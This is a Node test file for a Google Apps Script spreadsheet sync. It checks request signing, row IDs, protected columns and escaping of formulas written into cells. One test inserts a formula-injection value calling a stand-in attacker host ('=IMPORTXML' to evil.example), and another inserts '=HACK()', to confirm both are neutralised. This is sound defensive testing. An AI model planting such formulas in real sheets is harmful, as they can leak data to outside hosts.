// Runs Code.gs in Node against a small in-memory Sheet.
const assert = require('node:assert');
const crypto = require('node:crypto');
const fs = require('node:fs');
const path = require('node:path');
const { beforeEach, test } = require('node:test');
const vm = require('node:vm');

const SECRET = 'test-secret';
let grid, history, script, onFlush, calls, properties, whileSleeping;

const makeSheet = (name, cells) => ({
  getName: () => name,
  getLastRow: () => cells().length,
  getLastColumn: () => cells()[0].length,
  getMaxRows: () => 1000,
  insertColumnAfter: (col) => cells().forEach((row) => row.splice(col, 0, '')),
  setFrozenRows() {},
  getRange(row, col, rows = 1, cols = 1) {
    const range = {
      setNumberFormat: () => range,
      setFontWeight: () => range,
      getDisplayValues: () =>
        cells().slice(row - 1, row - 1 + rows).map((r) => r.slice(col - 1, col - 1 + cols)),
      setValues(values) {
        values.forEach((r, i) => (cells()[row - 1 + i] = [...r]));
        return range;
      },
      setValue: (value) => (cells()[row - 1][col - 1] = value),
    };
    return range;
  },
});
const sheet = makeSheet('Companies', () => grid);
const historySheet = makeSheet('Run_History', () => history);

beforeEach(() => {
  grid = [];
  history = null;
  calls = [];
  whileSleeping = () => {};
  onFlush = () => {};
  properties = { SHEET_SCRIPT_SECRET: SECRET, SPREADSHEET_ID: 'sheet' };
  const book = {
    getSheets: () => [sheet],
    getSheetByName: (name) => (name === 'Companies' ? sheet : history && historySheet),
    insertSheet: () => ((history = []), historySheet),
  };
  script = vm.createContext({
    console: { log() {} },
    LockService: { getScriptLock: () => ({ waitLock() {}, releaseLock() {} }) },
    PropertiesService: { getScriptProperties: () => ({
        getProperty: (key) => properties[key],
        setProperty: (key, value) => (properties[key] = value),
      }) },
    SpreadsheetApp: { openById: () => book, flush: () => onFlush() },
    UrlFetchApp: {
      fetch: (url, options) => (calls.push({ url, ...options }), { getResponseCode: () => 200 }),
    },
    ContentService: {
      MimeType: { JSON: 'json' },
      createTextOutput: (text) => ({ setMimeType: () => JSON.parse(text) }),
    },
    Utilities: {
      Charset: { UTF_8: 'utf8' },
      sleep: (time) => whileSleeping(time),
      getUuid: () => crypto.randomUUID(),
      // Apps Script returns signed bytes, so the test does too.
      computeHmacSha256Signature: (text, key) => [
        ...new Int8Array(crypto.createHmac('sha256', key).update(text, 'utf8').digest()),
      ],
    },
  });
  vm.runInContext(fs.readFileSync(path.join(__dirname, '../apps_script/Code.gs'), 'utf8'), script);
});

function send(request, { secret = SECRET, age = 0, tamper = (x) => x } = {}) {
  const timestamp = Math.floor(Date.now() / 1000) - age;
  const payload = JSON.stringify(request);
  const signature = crypto.createHmac('sha256', secret).update(`${timestamp}.${payload}`).digest('hex');
  const body = JSON.stringify({ timestamp, payload: tamper(payload), signature });
  return script.doPost({ postData: { contents: body } });
}

const read = () => send({ action: 'read' }).rows;
const addRow = (company, website = '') => grid.push([company, website, ...Array(11).fill('')]);

test('an empty Sheet gets its header row', () => {
  assert.deepEqual(read(), []);
  assert.equal(grid[0][0], 'Company');
  assert.equal(grid[0][12], 'Row ID');
});

test('an older Sheet works without the new column, and setup adds it beside the verdict', () => {
  read();
  addRow('Acme', 'acme.example');
  const id = read()[0]['Row ID'];
  const place = grid[0].indexOf('LH2 priority');
  grid.forEach((row) => row.splice(place, 1));
  const write = () => send({ action: 'write', updates: [{ id, values: { Verdict: 'PURSUE', 'LH2 priority': 'HIGH' } }] });
  assert.ok(!('LH2 priority' in read()[0]));
  assert.deepEqual(write().written, [id]);
  assert.ok(!grid[1].includes('HIGH'));
  script.addNewColumn_();
  script.addNewColumn_(); // A second time changes nothing.
  assert.equal(grid[0].filter((name) => name === 'LH2 priority').length, 1);
  assert.equal(grid[0][grid[0].indexOf('Verdict') + 1], 'LH2 priority');
  write();
  const { Company, Verdict, 'LH2 priority': priority, 'Row ID': same } = read()[0];
  assert.deepEqual([Company, Verdict, priority, same], ['Acme', 'PURSUE', 'HIGH', id]);
});

test('new rows get an ID once and keep it', () => {
  read();
  addRow('Zoë & Søn', 'zoe.example');
  addRow('');
  const [first, ...rest] = read();
  assert.equal(rest.length, 0);
  assert.match(first['Row ID'], /^[0-9a-f-]{36}$/);
  assert.equal(read()[0]['Row ID'], first['Row ID']);
});

test('a copied row and a made-up ID both get a new ID', () => {
  read();
  addRow('Acme');
  const original = read()[0]['Row ID'];
  grid.push([...grid[1]]);
  addRow('Other');
  grid[3][12] = 'my own id';
  const ids = read().map((row) => row['Row ID']);
  assert.equal(ids[0], original);
  assert.equal(new Set(ids).size, 3);
  assert.ok(!ids.includes('my own id'));
});

test('writing finds the row by ID after the Sheet was sorted', () => {
  read();
  addRow('Beta');
  addRow('Alpha');
  const beta = read()[0]['Row ID'];
  [grid[1], grid[2]] = [grid[2], grid[1]];
  assert.deepEqual(send({ action: 'write', updates: [{ id: beta, values: { Status: 'Queued' } }] }).written, [beta]);
  assert.deepEqual(grid.slice(1).map((r) => [r[0], r[2]]), [['Alpha', ''], ['Beta', 'Queued']]);
});

test('a row that moves during the write is reported, not claimed as written', () => {
  read();
  addRow('Beta');
  addRow('Alpha');
  const beta = read()[0]['Row ID'];
  onFlush = () => ([grid[1], grid[2]] = [grid[2], grid[1]]);
  const reply = send({ action: 'write', updates: [{ id: beta, values: { Status: 'Queued' } }] });
  assert.deepEqual([reply.written, reply.moved], [[], [beta]]);
});

test('a deleted row is reported and reviewer columns cannot be overwritten', () => {
  read();
  addRow('Acme', 'acme.example');
  const id = read()[0]['Row ID'];
  const reply = send({
    action: 'write',
    updates: [{ id: 'gone', values: { Status: 'x' } }, { id, values: { Company: 'Hacked', 'Row ID': 'x' } }],
  });
  assert.deepEqual(reply.missing, ['gone']);
  assert.deepEqual([grid[1][0], grid[1][12]], ['Acme', id]);
});

test('website text cannot become a formula', () => {
  read();
  addRow('Acme');
  const id = read()[0]['Row ID'];
  send({ action: 'write', updates: [{ id, values: { Why: '=IMPORTXML("http://evil.example")' } }] });
  assert.ok(grid[1][6].startsWith("'="));
});

test('unsigned, wrongly signed, old and altered requests are refused', () => {
  const refused = { ok: false, error: 'unauthorized' };
  assert.deepEqual(script.doPost({ postData: { contents: '{"action":"read"}' } }), refused);
  assert.deepEqual(script.doPost({ postData: { contents: 'not json' } }), refused);
  assert.deepEqual(send({ action: 'read' }, { secret: 'wrong' }), refused);
  assert.deepEqual(send({ action: 'read' }, { age: 301 }), refused);
  assert.deepEqual(send({ action: 'read' }, { tamper: () => '{"action":"write","updates":[]}' }), refused);
  assert.equal(grid.length, 0);
});

/** A person edits these cells: row, first column, last column. */
const edit = (row, first, last = first) =>
  script.onSheetEdit({
    range: { getSheet: () => sheet, getLastRow: () => row, getColumn: () => first, getLastColumn: () => last },
  });

test('an edited company starts one signed sync', () => {
  read();
  addRow('Acme', 'acme.example');
  edit(2, 1);
  assert.equal(calls[0].url, 'https://lh2-data-scout.vercel.app/api/sheet-edit');
  const { timestamp, payload, signature } = JSON.parse(calls[0].payload);
  assert.equal(
    signature, crypto.createHmac('sha256', SECRET).update(`${timestamp}.${payload}`).digest('hex'));
});

test('a name without a website waits longer, so the website can still be typed', () => {
  read();
  addRow('Acme');
  const waits = [];
  whileSleeping = (time) => waits.push(time);
  edit(2, 1);
  grid[1][1] = 'acme.example';
  edit(2, 2);
  assert.deepEqual(waits, [20000, 3000]);
});

test('while somebody keeps typing, only the last edit starts a sync', () => {
  read();
  addRow('Acme');
  whileSleeping = () => {
    whileSleeping = () => {};
    edit(2, 2);
  };
  edit(2, 1);
  assert.equal(calls.length, 1);
});

test('edits of the header, of other columns and by the agent start nothing', () => {
  read();
  addRow('Acme', 'acme.example');
  edit(1, 1);
  edit(2, 4, 6);
  assert.equal(calls.length, 0);
});

test('a run gets one line, which is updated later', () => {
  send({ action: 'history', runs: [['1', 'schedule', 'a', 'still working', '2', '1', '0', '0', '']] });
  send({ action: 'history', runs: [
    ['1', 'schedule', 'a', 'b', '2', '1', '1', '0', ''],
    ['2', 'sheet edit', 'c', 'd', '2', '0', '0', '0', '=HACK()'],
  ] });
  assert.equal(history.length, 3);
  assert.deepEqual([history[1][3], history[2][0], history[2][8]], ['b', '2', "'=HACK()"]);
});

test('the clock sends its own signed call, so the history can name it', () => {
  script.onClock();
  assert.equal(calls.length, 1);
  assert.ok(calls[0].url.endsWith('/api/sheet-edit'));
  assert.equal(JSON.parse(JSON.parse(calls[0].payload).payload).action, 'clock');
});

test('a row whose name was deleted does not hide another row with the same ID', () => {
  read();
  addRow('Acme');
  const id = read()[0]['Row ID'];
  grid.push([...grid[1]]);
  grid[1][0] = '';
  assert.deepEqual(read().map((row) => row['Row ID']), [id]);
});
